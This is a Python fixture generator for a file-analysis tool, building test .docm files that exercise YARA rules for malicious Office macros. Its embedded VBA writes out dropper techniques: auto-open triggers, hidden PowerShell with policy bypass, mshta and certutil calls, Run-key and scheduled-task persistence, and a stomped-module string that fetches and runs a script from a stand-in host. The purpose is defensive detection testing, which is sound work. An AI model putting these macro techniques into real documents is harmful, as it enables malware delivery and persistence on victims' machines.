#!/usr/bin/env python3
# scripts/misc/generate_macro_dropper_docm.py — fixture generator for
#
#   examples/office/macro-dropper.docm  — macros that exercise the VBA rules
#                                         in src/rules/office-macros.yar
#   examples/office/vba-stomped.docm    — a stomped module (T1564.007)
#
# Both carry a real vbaProject.bin (CFB + MS-OVBA-compressed source, built
# by vba_project_writer.py) deflated inside the zip, like a document saved
# by Word. Loupe decompresses the source and appends it to the YARA input
# (vbaYaraBuffer), so these fixtures cover that whole path. The macros are
# inert: the p-code is a stand-in, so Office would not run them.
#
# The .rels parts stay STORED so the raw-byte relationship rules
# (Office_Remote_Template_Injection etc.) still see them.
#
# Run from the repo root:
#     python scripts/misc/generate_macro_dropper_docm.py
import zipfile, pathlib, sys, io

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import vba_project_writer  # noqa: E402

ROOT = pathlib.Path(__file__).resolve().parent.parent.parent
OUT  = ROOT / 'examples' / 'office' / 'macro-dropper.docm'
OUT_STOMPED = ROOT / 'examples' / 'office' / 'vba-stomped.docm'

# ── Minimal OOXML scaffold ──────────────────────────────────────────
# Just enough for DocxParser to parse() without throwing. The
# document body is empty; we only need the magic + package shape.

CONTENT_TYPES = b'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
  <Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>
</Types>
'''

ROOT_RELS = b'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>
</Relationships>
'''

# `attachedTemplate` + Target="https://..." → Office_Remote_Template_Injection
DOC_RELS = b'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/vbaProject" Target="vbaProject.bin"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://example.com/loader.dotm" TargetMode="External"/>
</Relationships>
'''

DOCUMENT = b'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>Synthetic macro-dropper fixture for YARA coverage.</w:t></w:r></w:p>
  </w:body>
</w:document>
'''

CORE_PROPS = b'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"
                   xmlns:dc="http://purl.org/dc/elements/1.1/"
                   xmlns:dcterms="http://purl.org/dc/terms/"
                   xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <dc:title>macro-dropper fixture</dc:title>
  <dc:creator>Loupe test corpus</dc:creator>
</cp:coreProperties>
'''

# ── Macro source ────────────────────────────────────────────────────
# Comments name the rule each block anchors.
VBA_PAYLOAD = b'''Attribute VB_Name = "ThisDocument"

' VBA_AutoExec_Trigger / Office_Macro_Project_Present
Sub AutoOpen()
    Document_Open
End Sub

Sub Document_Open()
    Workbook_Open
End Sub

Sub Workbook_Open()
    Auto_Close
End Sub

Sub Auto_Close()
    Document_Close
End Sub

Sub Document_BeforeSave()
    Workbook_BeforeClose
End Sub

' VBA_Download_Capability  (HTTP object + saved response)
Sub PayloadFetch()
    Dim h As Object
    Set h = CreateObject("MSXML2.XMLHTTP")
    Set h = CreateObject("WinHttp.WinHttpRequest.5.1")
    Set h = CreateObject("Microsoft.XMLHTTP")
    Set h = CreateObject("MSXML2.ServerXMLHTTP")
    Set h = CreateObject("Net.WebClient")
    h.Open "GET", "https://example.com/payload.bin", False
    h.Send
End Sub

' VBA_File_System_Write
Sub FsDrop()
    Dim fso As Object, f As Object
    Set fso = CreateObject("Scripting.FileSystemObject")
    Set f = fso.CreateTextFile("C:\\Temp\\drop.bin", True)
    f.Write "payload"
    f.SaveToFile "C:\\Temp\\drop.bin", 2
    Dim s As Object
    Set s = CreateObject("ADODB.Stream")
End Sub

' VBA_Shell_Execution / VBA_PowerShell_Invocation /
' VBA_MSHTA_Invocation / VBA_Certutil_Decode
Sub RunShell()
    Dim wsh As Object
    Set wsh = CreateObject("WScript.Shell")
    wsh.Run "cmd.exe /c powershell -ep bypass -w hidden", 0, False
    wsh.Run "WinExec(""cmd /c whoami"")", 0, False
    wsh.Run "ShellExecute mshta http://example.org/loader.hta", 0, False
    wsh.Run "certutil -decode payload.b64 payload.exe", 0, False
End Sub

' VBA_Shell_Application_Abuse
Sub ShellAppAbuse()
    Dim sa As Object
    Set sa = CreateObject("Shell.Application")
    sa.ShellExecute "powershell", "-File evil.ps1", "", "open", 0
End Sub

' VBA_Registry_Manipulation
Sub RegPersist()
    Dim wsh As Object
    Set wsh = CreateObject("WScript.Shell")
    wsh.RegWrite "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Loader", "wscript loader.vbs", "REG_SZ"
    wsh.RegRead "HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Office"
    wsh.RegDelete "HKEY_CURRENT_USER\\Software\\Tmp"
    Debug.Print "HKLM"
End Sub

' VBA_Scheduled_Task_Persistence
Sub TaskPersist()
    Dim wsh As Object
    Set wsh = CreateObject("WScript.Shell")
    wsh.Run "schtasks /create /tn Updater /sc minute /tr cmd.exe", 0, True
    Set svc = CreateObject("Schedule.Service")
    Debug.Print "CurrentVersion\\Run"
    Debug.Print "Startup"
    Debug.Print "Win32_ScheduledJob"
End Sub

' VBA_GetObject_WMI / VBA_WbemDisp_WMI / VBA_Environment_Enumeration
Sub WmiRecon()
    Dim wmi As Object
    Set wmi = GetObject("winmgmts:\\\\.\\root\\cimv2")
    For Each p In wmi.ExecQuery("SELECT * FROM Win32_Process")
        Debug.Print p.Name
    Next
    Set sl = CreateObject("WbemScripting.SWbemLocator")
    Set wb = CreateObject("SWbemLocator")
    Debug.Print "wbemdisp.dll"
    Debug.Print Win32_ComputerSystem
    Debug.Print "ComputerName"
    Debug.Print Environ("USERNAME")
    Debug.Print Application.UserName
End Sub

' VBA_Obfuscation_Techniques  (2 of StrReverse / CallByName / base64)
Sub Obfuscated()
    Dim s As String
    s = Chr(80) & Chr(111) & Chr(119)
    s = ChrW(65) & Asc("B")
    s = StrReverse(s)
    s = Replace(s, "X", "")
    s = Mid(s, 1, 4)
    s = Join(Array(s, "tail"), "-")
    Dim raw() As Byte
    raw = FromBase64String("ZGVtbw==")
    CallByName Application, "Run", VbMethod
End Sub

' VBA_Sleep_Delay
Sub Anti()
    Sleep 5000
    Application.Wait Now + TimeValue("00:00:05")
    Declare PtrSafe Sub Sleep Lib "kernel32" (ByVal ms As Long)
    Application.OnTime Now + 1, "Anti"
End Sub

' VBA_NewObject_PowerShell
Sub NewObjPosh()
    Shell "powershell.exe -Command New-Object System.Net.WebClient"
End Sub

' VBA_ActiveX_Control  (fires when the control paints, no click needed)
Sub InkPicture1_Painting(ByVal hDC As Long, ByVal Rect As Long)
    AutoOpen
End Sub
'''

# ── Stomped project ─────────────────────────────────────────────────
# The module's source was replaced by its Attribute lines; the p-code
# still holds the dropper's strings. VbaProject flags the mismatch.
STOMPED_SOURCE = 'Attribute VB_Name = "ThisDocument"\r\nAttribute VB_Base = "1Normal.ThisDocument"\r\n'
STOMPED_PCODE = vba_project_writer.pcode_with_strings(
    'Document_Open', 'WScript.Shell', 'Run',
    'powershell -nop -w hidden -c iex (iwr http://stage.example.invalid/p.ps1)')



def _write_stored(zf: zipfile.ZipFile, name: str, data: bytes) -> None:
    """Write a zip entry with compression method 0 (STORED) so the raw
    bytes of `data` appear contiguously in the resulting .docm —
    required so YARA's substring-match conditions hit on the
    payload literals."""
    zi = zipfile.ZipInfo(name)
    zi.compress_type = zipfile.ZIP_STORED
    # Pin a stable mtime so SOURCE_DATE_EPOCH-style determinism holds
    # across regenerations (matches OneNote / PCAP fixture style).
    zi.date_time = (1980, 1, 1, 0, 0, 0)
    zf.writestr(zi, data)


def _docm(vba_bin: bytes) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w') as zf:
        _write_stored(zf, '[Content_Types].xml',          CONTENT_TYPES)
        _write_stored(zf, '_rels/.rels',                   ROOT_RELS)
        _write_stored(zf, 'word/_rels/document.xml.rels',  DOC_RELS)
        _write_stored(zf, 'word/document.xml',             DOCUMENT)
        _write_stored(zf, 'docProps/core.xml',             CORE_PROPS)
        zi = zipfile.ZipInfo('word/vbaProject.bin', date_time=(1980, 1, 1, 0, 0, 0))
        zi.compress_type = zipfile.ZIP_DEFLATED
        zf.writestr(zi, vba_bin)
    return buf.getvalue()


def main() -> None:
    OUT.parent.mkdir(parents=True, exist_ok=True)
    dropper = vba_project_writer.build([{
        'name': 'ThisDocument', 'document': True,
        'source': VBA_PAYLOAD.decode('latin-1').replace('\r\n', '\n').replace('\n', '\r\n'),
        'pcode': vba_project_writer.pcode_with_strings('AutoOpen'),
    }])
    stomped = vba_project_writer.build([{
        'name': 'ThisDocument', 'document': True,
        'source': STOMPED_SOURCE, 'pcode': STOMPED_PCODE,
    }])
    for path, vba_bin in ((OUT, dropper), (OUT_STOMPED, stomped)):
        data = _docm(vba_bin)
        path.write_bytes(data)
        sys.stdout.write(f'Wrote {path}  ({len(data)} bytes)\n')


if __name__ == '__main__':
    main()
